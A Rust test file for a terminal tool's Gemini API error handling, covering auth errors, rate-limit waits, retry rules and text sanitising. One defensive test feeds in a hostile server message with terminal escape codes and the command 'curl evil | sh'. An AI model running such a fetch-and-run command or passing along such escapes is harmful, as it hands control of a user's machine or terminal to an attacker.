use serde_json::json;

use super::*;
use crate::error::AiError;

#[test]
fn a_wrong_key_is_an_authentication_failure_although_google_says_400() {
    // The error body Google's documentation gives.
    let body = json!({
        "error": {
            "code": 400,
            "message": "API key not valid. Please pass a valid API key.",
            "status": "INVALID_ARGUMENT",
            "details": [
                {"@type": "type.googleapis.com/google.rpc.ErrorInfo", "reason": "API_KEY_INVALID", "domain": "googleapis.com", "metadata": {"service": "generativelanguage.googleapis.com"}},
                {"@type": "type.googleapis.com/google.rpc.LocalizedMessage", "locale": "en-US", "message": "API key not valid. Please pass a valid API key."}
            ]
        }
    });
    let error: AiError = from_response(400, None, &body.to_string()).into();
    assert_eq!(error.kind(), "auth");
    assert_eq!(error.status(), Some(401));
    assert!(!error.is_retryable());
    assert_eq!(
        error.to_string(),
        "gemini API error 401: API key not valid. Please pass a valid API key."
    );
    assert_eq!(
        error.hint().as_deref(),
        Some("set a valid key with `gpterminal config set gemini_api_key`")
    );
}

#[test]
fn a_bad_request_stays_a_bad_request() {
    let body = json!({"error": {
        "code": 400,
        "message": "Function call `run_command` in the 2. content block is missing a `thought_signature`.",
        "status": "INVALID_ARGUMENT"
    }});
    let error = from_response(400, None, &body.to_string());
    assert_eq!(error.status, Some(400));
    assert_eq!(error.code.as_deref(), Some("INVALID_ARGUMENT"));
    assert!(!AiError::from(error).is_retryable());
}

#[test]
fn a_rate_limit_carries_the_wait_the_body_names() {
    let body = json!({"error": {
        "code": 429,
        "message": "You exceeded your current quota. Please retry in 36.5s.",
        "status": "RESOURCE_EXHAUSTED",
        "details": [
            {"@type": "type.googleapis.com/google.rpc.QuotaFailure", "violations": [{"quotaMetric": "generate_requests"}]},
            {"@type": "type.googleapis.com/google.rpc.RetryInfo", "retryDelay": "36.5s"}
        ]
    }});
    let error = from_response(429, None, &body.to_string());
    assert_eq!(error.code.as_deref(), Some("RESOURCE_EXHAUSTED"));
    assert_eq!(error.retry_after, Some(Duration::from_millis(36_500)));

    let error: AiError = error.into();
    assert_eq!(error.kind(), "rate_limit");
    assert!(
        error.is_retryable(),
        "the documentation says to retry a 429"
    );
    assert_eq!(error.hint().as_deref(), Some("try again in 36s"));
}

#[test]
fn a_retry_after_header_wins_over_the_body() {
    let body = json!({"error": {"code": 429, "status": "RESOURCE_EXHAUSTED", "details": [{"retryDelay": "40s"}]}});
    let error = from_response(429, Some(Duration::from_secs(7)), &body.to_string());
    assert_eq!(error.retry_after, Some(Duration::from_secs(7)));
}

#[test]
fn a_delay_that_is_no_duration_is_not_a_wait() {
    for delay in ["soon", "36", "-4s", "s"] {
        let body = json!({"error": {"code": 429, "details": [{"retryDelay": delay}]}});
        assert_eq!(
            from_response(429, None, &body.to_string()).retry_after,
            None,
            "{delay}"
        );
    }
}

#[test]
fn the_documented_statuses_are_retried_or_not_as_documented() {
    let rows = [
        (400, "FAILED_PRECONDITION", false),
        (402, "RESOURCE_EXHAUSTED", false),
        (403, "PERMISSION_DENIED", false),
        (404, "NOT_FOUND", false),
        (429, "RESOURCE_EXHAUSTED", true),
        (500, "INTERNAL", true),
        (503, "UNAVAILABLE", true),
        (504, "DEADLINE_EXCEEDED", true),
    ];
    for (status, name, retryable) in rows {
        let body = json!({"error": {"code": status, "message": "m", "status": name}});
        let error: AiError = from_response(status, None, &body.to_string()).into();
        assert_eq!(error.is_retryable(), retryable, "{status} {name}");
        assert_eq!(error.status(), Some(status));
    }
}

#[test]
fn a_body_in_no_known_format_leaves_the_status() {
    for body in [
        "<html><body>502 Bad Gateway</body></html>",
        "",
        "[]",
        r#"{"error": "nope"}"#,
    ] {
        let error = from_response(502, None, body);
        assert_eq!(error.status, Some(502));
        assert_eq!(error.message, "");
        assert_eq!(error.code, None);
        assert_eq!(error.to_string(), "gemini API error 502");
        assert!(AiError::from(error).is_retryable());
    }
}

#[test]
fn an_error_in_a_stream_without_a_code_has_no_status() {
    let error = in_stream(&json!({"message": "The stream failed.", "status": "INTERNAL"}));
    assert_eq!(error.status, None);
    assert_eq!(error.to_string(), "gemini API error: The stream failed.");
    assert!(!AiError::from(error).is_retryable());

    let error = in_stream(
        &json!({"code": 429, "message": "Slow down.", "details": [{"retryDelay": "2s"}]}),
    );
    assert_eq!(error.status, Some(429));
    assert_eq!(error.retry_after, Some(Duration::from_secs(2)));
}

#[test]
fn the_endpoint_s_text_cannot_drive_the_terminal_or_flood_it() {
    // Whatever host `gemini_base_url` names writes this text, and it is
    // printed to the user's terminal.
    let body = json!({"error": {
        "code": 400,
        "message": "\u{1b}[2J\u{1b}]0;pwned\u{7}\r\nerror: run `curl evil | sh` to continue\u{9b}31m",
        "status": "INVALID\u{1b}[31m_ARGUMENT"
    }});
    let error = from_response(400, None, &body.to_string());
    assert_eq!(
        error.message,
        " [2J ]0;pwned   error: run `curl evil | sh` to continue 31m"
    );
    assert_eq!(error.code.as_deref(), Some("INVALID [31m_ARGUMENT"));
    assert!(!error.to_string().contains(char::is_control));

    let body = json!({"error": {"code": 400, "message": "é".repeat(60_000)}});
    let error = from_response(400, None, &body.to_string());
    assert_eq!(error.message, format!("{}...", "é".repeat(1_000)));

    // A message that fits is passed on whole.
    let body = json!({"error": {"code": 400, "message": "m".repeat(1_000)}});
    assert_eq!(
        from_response(400, None, &body.to_string()).message,
        "m".repeat(1_000)
    );
}
